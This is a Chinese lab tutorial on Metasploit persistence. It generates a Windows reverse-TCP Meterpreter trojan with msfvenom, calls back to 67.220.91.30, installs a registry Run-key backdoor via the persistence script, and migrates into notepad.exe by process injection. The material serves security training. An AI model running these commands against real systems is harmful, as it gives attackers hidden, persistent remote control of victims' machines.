---
title: "Metasploit 权限维持"
date: 2026-05-27T09:00:00+08:00
categories: ["渗透测试"]
tags: ["渗透测试", "权限维持", "C2框架"]
description: "通过使用meterpreter模块加入后门和进程迁移，了解并掌握meterpreter如何使用。"
---

## 【实验目的】

通过使用meterpreter模块加入后门和进程迁移，了解并掌握meterpreter如何使用。

## 【知识点】

权限维持

## 【实验原理】

黑客可以通过将后门程序添加到系统启动文件夹或通过注册表运行键引用来进行权限持久化。添加的后门程序将在用户登录的上下文中启动，并且将具有与账户相关联的权限等级。

> 以下的注册表路径都是注册表的启动项:
> HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run
> HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\RunOnce
> HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnceEx
> HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\RunServices
> HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\RunServicesOnce
> HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run
> HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\RunOnce
> HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnceEx
> HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\RunServices
> HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\RunServicesOnce

进程注入是一种广泛应用于恶意软件和无文件攻击中的逃避技术，这意味着可以将自定义代码运行在另一个进程的地址空间内。进程注入提高了隐蔽性，也实现了持久化。

## 【软件工具】

- 服务器：Windows Server 2008 1台；防火墙 1台；Kali Linux台；
- 交换机/路由：路由器 1台；
- 软件：Meatasploit；

## 【实验拓扑】

![Metasploit 权限维持：【实验拓扑】 配图 1](/images/security/sec-efc93227313d.webp)

## 【实验预期】

1.前期准备windows木马
2.meterpreter模块添加后门
3.meterpreter模块进程注入迁移

## 【实验步骤】

### 1.前期准备工作

#### （1）登录攻击机1-kali Linux

单击上方菜单栏中的【环境申请】按钮启动实验拓扑，选择拓扑图中左上方的【攻击机1-kali Linux】，按右键，在弹出的菜单中选择【控制台】，输入用户名密码root/com.1234，登录【攻击机1-kali Linux】界面，如下图所示。

![Metasploit 权限维持：（1）登录攻击机1-kali Linux 配图 2](/images/security/sec-efc93227313d.webp)

#### （2）生成windows木马

登录攻击机1-kali Linux界面，右键桌面，弹出的菜单栏中选择【Open Terminal Here】，打开攻击机1-kali Linux终端，如下图所示。

![Metasploit 权限维持：（2）生成windows木马 配图 3](/images/security/sec-6beac2af503f.webp)

在攻击机1-kali Linux终端中以下命令并按下回车，在桌面生成Windows反向连接Shell木马，如下图所示。

```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=67.220.91.30 LPORT=4444 -f exe -a x64 >shell.exe
```

![Metasploit 权限维持：（2）生成windows木马 配图 4](/images/security/sec-37e59a07cd6f.webp)

> 注：-p ：指定使用的payload为windows 64位的反向TCP连接。
>
> LHOST： 指定本机监听IP。
>
> LPORT ：指定本机监听端口。
>
> -a :指定为64位的程序
>
> -f 指定为exe，并生成名为shell.exe。

输入`msfconsole`命令并按下回车键，进入Metasploit控制台界面，如下图所示。

![Metasploit 权限维持：（2）生成windows木马 配图 5](/images/security/sec-f0da8dc6cfa3.webp)

使用use参数选择指定模块，输入以下命令选择指定监听模块并按下回车，进入该模块如下图所示。

```
use exploit/multi/handler
```

![Metasploit 权限维持：（2）生成windows木马 配图 6](/images/security/sec-8d872d7644d8.webp)

使用【option】或【show option】命令显示需填写的参数选项，本实验以【option】命令为例子输入命令并按下回车，本模块默认使用的payload为【generic/shell_reverse_tcp】，而本实验使用payload的是`windows/x64/meterpreter/reverse_tcp`，如下图所示。

![Metasploit 权限维持：（2）生成windows木马 配图 7](/images/security/sec-310db1dab8fd.webp)

输入以下命令并按回车，使用set命令，更改payload为windows/x64/meterpreter/reverse_tcp，如下图所示。

```
set payload windows/x64/meterpreter/reverse_tcp
```

![Metasploit 权限维持：（2）生成windows木马 配图 8](/images/security/sec-7bde34af5ea4.webp)

再次使用options命令，查看是否已设置正确，如下图所示。

![Metasploit 权限维持：（2）生成windows木马 配图 9](/images/security/sec-664c2d9c2cc3.webp)

在上图【Required】列中的LHOST表示为必填项，输入以下命令并按回车，使用set命令设置本机监听IP，如下图所示。

```
set LHOST 67.220.91.30
```

![Metasploit 权限维持：（2）生成windows木马 配图 10](/images/security/sec-48f0ebd7a918.webp)

再次使用options命令，查看是否已设置正确，如下图所示。

![Metasploit 权限维持：（2）生成windows木马 配图 11](/images/security/sec-89d1564d7c63.webp)

输入`run`命令并按回车，开启监听并在后台运行，如下图所示。

![Metasploit 权限维持：（2）生成windows木马 配图 12](/images/security/sec-b209d0c6eb1a.webp)

#### （3）进入目标网站的远程桌面并执行shell文件

右键桌面，弹出的菜单栏中选择【Open Terminal Here】，打开操作机终端，如下图所示。

![Metasploit 权限维持：（3）进入目标网站的远程桌面并执行shell文件 配图 13](/images/security/sec-6beac2af503f.webp)

输入以下命令并按回车，使用rdesktop命令远程目标服务器，并开启Kali Linux本机的共享目录，共享目录在root用户的桌面，最后使用800x600的分辨率，如下图所示。

```
rdesktop -u hacker -p Admin@123. 202.1.10.34 -r disk:h=/root/Desktop -g 800x600
```

![Metasploit 权限维持：（3）进入目标网站的远程桌面并执行shell文件 配图 14](/images/security/sec-25d0abe65df2.webp)

> 注：由第六单元的子任务利用系统配置错误进行提权对其添加用户，用户名为【hacker】，密码为【Admin@123.】。

当显示【Do you trust this certificate （yes/no）?】，输入yes并按回车，弹出目标服务器的远程桌面窗口，等待用户相关配置，至到进入桌面，如下图所示。

![Metasploit 权限维持：（3）进入目标网站的远程桌面并执行shell文件 配图 15](/images/security/sec-a6c3c5df7ea9.webp)

![Metasploit 权限维持：（3）进入目标网站的远程桌面并执行shell文件 配图 16](/images/security/sec-67f7bc398fee.webp)

关闭该窗口，再次输入以下命令并按回车，如下图所示。

```
rdesktop -u hacker -p Admin@123. 202.1.10.34 -r disk:h=/root/Desktop -g 800x600
```

![Metasploit 权限维持：（3）进入目标网站的远程桌面并执行shell文件 配图 17](/images/security/sec-14209f567e44.webp)

> 注：此步骤重新刷新kali linux 共享到目标主机的连接。

弹出窗口后，单击任务栏的【文件夹】图标，并单击左侧的【计算机】链接，可看到在其他下方显示【kali上的h系统文件夹】，即表明远程成功同时开启Kali Linux本机的共享目录，如下图所示。

![Metasploit 权限维持：（3）进入目标网站的远程桌面并执行shell文件 配图 18](/images/security/sec-3fef8acb4895.webp)

双击【kali上的h系统文件夹】，进入Kali Linux本机的共享目录，并复制【shell.exe】至桌面，双击【shell.exe】，如下图所示。

![Metasploit 权限维持：（3）进入目标网站的远程桌面并执行shell文件 配图 19](/images/security/sec-048402e09bfd.webp)

回到Metasploit控制台界面，成功返回了一个session会话并进入meterpreter模块，如下图所示。

![Metasploit 权限维持：（3）进入目标网站的远程桌面并执行shell文件 配图 20](/images/security/sec-1dabc9ca4af0.webp)

### 2.meterpreter模块添加自启项后门

输入以下命令并回车，使用run命令执行persistence设置启动项进行权限维持，以5秒一次向攻击机1-kali Linux发送反向TCP连接请求，同时生成vbs的payload后门文件，放置在`C:\Users\hacker\AppData\Local\Temp`缓存目录下，如下图所示。

```
run persistence -P windows/x64/meterpreter/reverse_tcp -X -i 5 -p 4444 -r 67.220.91.30
```

![Metasploit 权限维持：2.meterpreter模块添加自启项后门 配图 21](/images/security/sec-0932e325378c.webp)

> 注：以下persistence模块参数详解：
> -P=指定payload如：windows/x64/meterpreter/reverse_tcp ；
> -X=指定设置后门开机自启动，注册表默认路径为（HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run）
> -i=指定每次连接尝试之间的时间间隔（秒）
> -r=执行需反向连接的IP，即攻击机1-kali Linux

使用exit命令，退出进程，如下图所示。

![Metasploit 权限维持：2.meterpreter模块添加自启项后门 配图 22](/images/security/sec-c23ff676d339.webp)

使用run命令继续开启监听，等待几秒后自动返回新的session会话，如下图所示。

![Metasploit 权限维持：2.meterpreter模块添加自启项后门 配图 23](/images/security/sec-a0af4f06d12b.webp)

> 注：在远程窗口中若出现，弹窗可单击【关闭程序】选项，等待几分钟即返回session会话，如下图所示。

![Metasploit 权限维持：2.meterpreter模块添加自启项后门 配图 24](/images/security/sec-e814fec9b345.webp)

### 3.meterpreter模块进程注入迁移

使用【getpid】命令查看当前进程的PID值为3012（以实际显示的pid值为准），如下图所示。

![Metasploit 权限维持：3.meterpreter模块进程注入迁移 配图 25](/images/security/sec-9eaeac566d70.webp)

使用ps命令，查看目标服务器的进程列表，如下图所示。

![Metasploit 权限维持：3.meterpreter模块进程注入迁移 配图 26](/images/security/sec-d4fa43439993.webp)

同时在usr列中显示【WIN-2008\hacker】，显示进程为程序名为【CRPfAHeEaujqUa.exe】PID值为3012，如下图所示。

![Metasploit 权限维持：3.meterpreter模块进程注入迁移 配图 27](/images/security/sec-953e8f20e716.webp)

输入以下命令并按回车，使用run命令执行/post/windows/manage/migreate模块，自动可进行生成新的进程进行注入迁移，由【CRPfAHeEaujqUa.exe】PID值为3012，迁移新的进程PID值为2792，【CRPfAHeEaujqUa.exe】放置在`C:\Users\hacker\AppData\Local\Temp`缓存目录下，如下所示。

```
run post/windows/manage/migrate
```

![Metasploit 权限维持：3.meterpreter模块进程注入迁移 配图 28](/images/security/sec-608c911e67d9.webp)

使用getuid命令查看进程注入迁移后的PID值为2792，如下图所示。

![Metasploit 权限维持：3.meterpreter模块进程注入迁移 配图 29](/images/security/sec-08169e0a1e9c.webp)

再次使用ps命令，找到对应的PID值2792，发现生成新的进程notepad.exe，即记事本程序，如下图所示。

![Metasploit 权限维持：3.meterpreter模块进程注入迁移 配图 30](/images/security/sec-6bb01834550a.webp)

## 【实验结论】

通过上述操作，使用meterpreter模块加入后门和进程迁移，了解并掌握meterpreter如何使用，符合实验预期。
